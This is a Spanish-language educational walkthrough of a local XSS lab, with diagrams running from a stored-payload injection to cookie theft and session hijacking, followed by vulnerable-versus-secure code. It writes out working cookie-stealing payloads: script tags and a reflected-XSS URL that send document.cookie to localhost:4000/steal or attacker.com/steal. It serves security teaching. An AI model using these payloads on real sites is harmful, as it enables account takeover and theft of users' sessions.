# 🎯 Flujo de Ataque XSS - Diagrama Visual

Este documento explica visualmente cómo funciona el ataque XSS completo, desde la inyección hasta el session hijacking.

## 📊 Arquitectura del Laboratorio

```
┌─────────────────────────────────────────────────────────────────┐
│                         LABORATORIO XSS                         │
└─────────────────────────────────────────────────────────────────┘

┌─────────────────────┐              ┌────────────────────────┐
│  APLICACIÓN         │              │  SERVIDOR ATACANTE     │
│  VULNERABLE         │              │                        │
│  localhost:3000     │              │  localhost:4000        │
│                     │              │                        │
│  ┌───────────────┐  │              │  ┌──────────────────┐  │
│  │ Frontend      │  │              │  │ Panel Control    │  │
│  │ - Login       │  │              │  │ - Cookies robadas│  │
│  │ - Comentarios │  │              │  │ - Auto-refresh   │  │
│  │ - Búsqueda    │  │              │  └──────────────────┘  │
│  │ - Perfil      │  │              │                        │
│  └───────────────┘  │              │  ┌──────────────────┐  │
│                     │              │  │ Endpoints        │  │
│  ┌───────────────┐  │              │  │ /steal (GET)     │  │
│  │ Backend       │  │              │  │ /steal (POST)    │  │
│  │ - Auth        │  │              │  │ /evil.js         │  │
│  │ - Cookies     │  │              │  └──────────────────┘  │
│  │ - VULNERABLE  │  │              │                        │
│  └───────────────┘  │              │  ┌──────────────────┐  │
│                     │              │  │ Páginas          │  │
└─────────────────────┘              │  │ - malicious.html │  │
                                     │  │ - instructions   │  │
                                     └──│ - panel.html     │  │
                                        └──────────────────┘  │
                                        └────────────────────┘
```

## 🔄 Flujo Completo del Ataque

### Fase 1: Preparación

```
┌──────────┐
│ ATACANTE │
└────┬─────┘
     │
     │ 1. Inicia servidores
     ▼
┌─────────────────────┐     ┌──────────────────┐
│ Vulnerable App      │     │ Attacker Server  │
│ localhost:3000      │     │ localhost:4000   │
│ ✅ RUNNING          │     │ ✅ LISTENING     │
└─────────────────────┘     └──────────────────┘
```

### Fase 2: Inyección del Payload (STORED XSS)

```
┌──────────┐
│ ATACANTE │
└────┬─────┘
     │
     │ 2. Se loguea como usuario malicioso
     ▼
┌─────────────────────────────────────────────┐
│  Vulnerable App - Comentarios               │
│                                             │
│  [Comentario nuevo]                         │
│  ┌────────────────────────────────────────┐│
│  │ <script>                               ││
│  │ fetch('http://localhost:4000/steal',{  ││
│  │   method:'POST',                       ││
│  │   body:JSON.stringify({                ││
│  │     cookie:document.cookie             ││
│  │   })                                   ││
│  │ })                                     ││
│  │ </script>                              ││
│  └────────────────────────────────────────┘│
│  [Publicar]                                 │
└─────────────────────────────────────────────┘
     │
     │ 3. Payload guardado en la BD
     ▼
┌─────────────────────┐
│  Base de Datos      │
│  (En memoria)       │
│                     │
│  comments: [        │
│    {                │
│      comment: "<script>..." │
│      username: "atacante"   │
│    }                │
│  ]                  │
└─────────────────────┘
```

### Fase 3: Ejecución y Robo de Cookie

```
┌──────────┐
│ VÍCTIMA  │ 
└────┬─────┘
     │
     │ 4. Navega a la sección de comentarios
     ▼
┌─────────────────────────────────────────────┐
│  Vulnerable App - Comentarios               │
│                                             │
│  📝 Comentarios:                            │
│  ┌────────────────────────────────────────┐│
│  │ [PAYLOAD XSS SE EJECUTA]               ││
│  │ ⚡ JavaScript ejecutándose...          ││
│  └────────────────────────────────────────┘│
└─────────────────────────────────────────────┘
     │
     │ 5. Script roba cookie
     ▼
  document.cookie
     │
     │ 6. Envía cookie al atacante
     ▼
┌─────────────────────────────────────────────┐
│  POST http://localhost:4000/steal          │
│  {                                          │
│    "cookie": "sessionId=abc123...",         │
│    "url": "http://localhost:3000",          │
│    "userAgent": "Mozilla/5.0..."            │
│  }                                          │
└─────────────────────────────────────────────┘
     │
     │ 7. Cookie almacenada
     ▼
┌─────────────────────┐
│ Attacker Server     │
│                     │
│ stolenCookies: [    │
│   {                 │
│     id: 1,          │
│     cookie: "sessionId=abc123", │
│     timestamp: "..." │
│   }                 │
│ ]                   │
└─────────────────────┘
```

### Fase 4: Visualización en Panel

```
┌──────────┐
│ ATACANTE │
└────┬─────┘
     │
     │ 8. Abre panel de control
     ▼
┌─────────────────────────────────────────────┐
│  Panel del Atacante                         │
│  http://localhost:4000/panel.html           │
│                                             │
│  📊 Cookies Capturadas: 1                   │
│  🔐 Sesiones Únicas: 1                      │
│  ⏰ Última Captura: 5s ago                  │
│                                             │
│  ┌────────────────────────────────────────┐│
│  │ Cookie #1                              ││
│  │ ─────────────────────────────────────  ││
│  │ 🍪 sessionId=abc123...                ││
│  │ 🌐 http://localhost:3000              ││
│  │ 💻 Chrome/120                         ││
│  │                                        ││
│  │ [📋 Copiar SessionId]                 ││
│  └────────────────────────────────────────┘│
└─────────────────────────────────────────────┘
```

### Fase 5: Session Hijacking

```
┌──────────┐
│ ATACANTE │
└────┬─────┘
     │
     │ 9. Copia sessionId robada
     │    "abc123..."
     │
     │ 10. Abre navegador modo incógnito
     ▼
┌─────────────────────────────────────────────┐
│  Vulnerable App (Modo Incógnito)            │
│                                             │
│  [Login]                                    │
│  Usuario: cualquiera                        │
│  Password: cualquiera                       │
│                                             │
│  [Entrar] ✅                                │
└─────────────────────────────────────────────┘
     │
     │ 11. Va a "Session Hijacking"
     ▼
┌─────────────────────────────────────────────┐
│  Session Hijacking                          │
│                                             │
│  Tu sessionId actual:                       │
│  xyz789...                                  │
│                                             │
│  Ingresar sessionId robada:                 │
│  ┌────────────────────────────────────────┐│
│  │ abc123...                              ││
│  └────────────────────────────────────────┘│
│                                             │
│  [Secuestrar Sesión]                        │
└─────────────────────────────────────────────┘
     │
     │ 12. Envía sessionId robada al backend
     ▼
┌─────────────────────────────────────────────┐
│  POST /api/verify-session                   │
│  {                                          │
│    "sessionId": "abc123..."                 │
│  }                                          │
└─────────────────────────────────────────────┘
     │
     │ 13. Backend valida y acepta la sesión
     ▼
┌─────────────────────────────────────────────┐
│  ✅ ¡Sesión Secuestrada!                    │
│                                             │
│  Bienvenido, VÍCTIMA                        │
│                                             │
│  Ahora tienes acceso completo a la cuenta   │
│  de la víctima sin conocer su contraseña    │
└─────────────────────────────────────────────┘
```

## 🎯 Tipos de Vectores XSS

### 1. Stored XSS (Persistente)

```
Usuario Malicioso              Base de Datos           Usuario Víctima
      │                             │                        │
      │ 1. Inyecta payload          │                        │
      ├────────────────────────────>│                        │
      │                             │                        │
      │                             │  2. Visita página      │
      │                             │<───────────────────────│
      │                             │                        │
      │                             │  3. Carga payload      │
      │                             ├───────────────────────>│
      │                             │                        │
      │  4. Cookie robada           │  ⚡ Ejecución          │
      │<────────────────────────────┼────────────────────────│
      │                             │                        │
```

**Ejemplo:**
```javascript
// En comentarios
<script>fetch('http://localhost:4000/steal?c='+document.cookie)</script>
```

### 2. Reflected XSS

```
Atacante                    Víctima                  Servidor
   │                           │                        │
   │ 1. Crea URL maliciosa     │                        │
   │                           │                        │
   │ 2. Envía link a víctima   │                        │
   ├──────────────────────────>│                        │
   │                           │                        │
   │                           │ 3. Click en link       │
   │                           ├───────────────────────>│
   │                           │                        │
   │                           │ 4. Responde con payload│
   │                           │<───────────────────────│
   │                           │                        │
   │                           │ ⚡ Ejecución inmediata │
   │                           │                        │
   │  5. Cookie robada         │                        │
   │<──────────────────────────┤                        │
   │                           │                        │
```

**Ejemplo:**
```
http://localhost:3000/error?message=<script>fetch('http://localhost:4000/steal?c='+document.cookie)</script>
```

### 3. DOM-based XSS

```
Usuario                     Frontend (JavaScript)          Servidor
   │                              │                           │
   │ 1. Envía input               │                           │
   ├─────────────────────────────>│                           │
   │                              │                           │
   │                              │ 2. Manipula DOM           │
   │                              │    innerHTML = input      │
   │                              │                           │
   │                              │ ⚡ Ejecución local        │
   │                              │    (sin ir al servidor)   │
   │                              │                           │
```

**Ejemplo:**
```javascript
// En el cliente
element.innerHTML = userInput; // ❌ VULNERABLE
```

## 🛡️ Defensa vs Vulnerabilidad

### ❌ Código Vulnerable

```javascript
// Backend (server.js)
app.post('/api/comments', (req, res) => {
  const { comment } = req.body;
  comments.push({
    comment: comment  // ❌ NO sanitizado
  });
});

// Frontend (app.js)
commentsList.innerHTML = data.comments.map(c => `
  <p>${c.comment}</p>  // ❌ XSS aquí
`).join('');
```

### ✅ Código Seguro

```javascript
// Backend (server.js)
const DOMPurify = require('dompurify');

app.post('/api/comments', (req, res) => {
  const { comment } = req.body;
  const clean = DOMPurify.sanitize(comment); // ✅ Sanitizado
  comments.push({
    comment: clean
  });
});

// Frontend (app.js)
data.comments.forEach(c => {
  const p = document.createElement('p');
  p.textContent = c.comment; // ✅ textContent en vez de innerHTML
  commentsList.appendChild(p);
});

// Cookies seguras
res.cookie('sessionId', sessionId, {
  httpOnly: true,    // ✅ No accesible desde JS
  secure: true,      // ✅ Solo HTTPS
  sameSite: 'strict' // ✅ Protección CSRF
});
```

## 📈 Escalada del Ataque

```
1. Reconocimiento
   └─> Identificar inputs del usuario

2. Prueba Básica
   └─> <script>alert(1)</script>

3. Confirmar XSS
   └─> Ver alerta en navegador

4. Robo de Cookie
   └─> fetch('http://attacker.com/steal?c='+document.cookie)

5. Session Hijacking
   └─> Usar cookie robada para autenticarse

6. Persistencia
   └─> Crear backdoor, modificar perfil, etc.
```

## 🎓 Conclusión

Este laboratorio te enseña:

1. ✅ **Cómo funcionan los XSS** - Diferentes vectores y técnicas
2. ✅ **Impacto real** - Robo de sesiones, secuestro de cuentas
3. ✅ **Herramientas** - Burp Suite, DevTools, análisis de tráfico
4. ✅ **Defensa** - Cómo proteger aplicaciones contra XSS

**Recuerda:** El objetivo es aprender a proteger, no a atacar.

---

**¡Usa este conocimiento de forma ética! 🛡️**
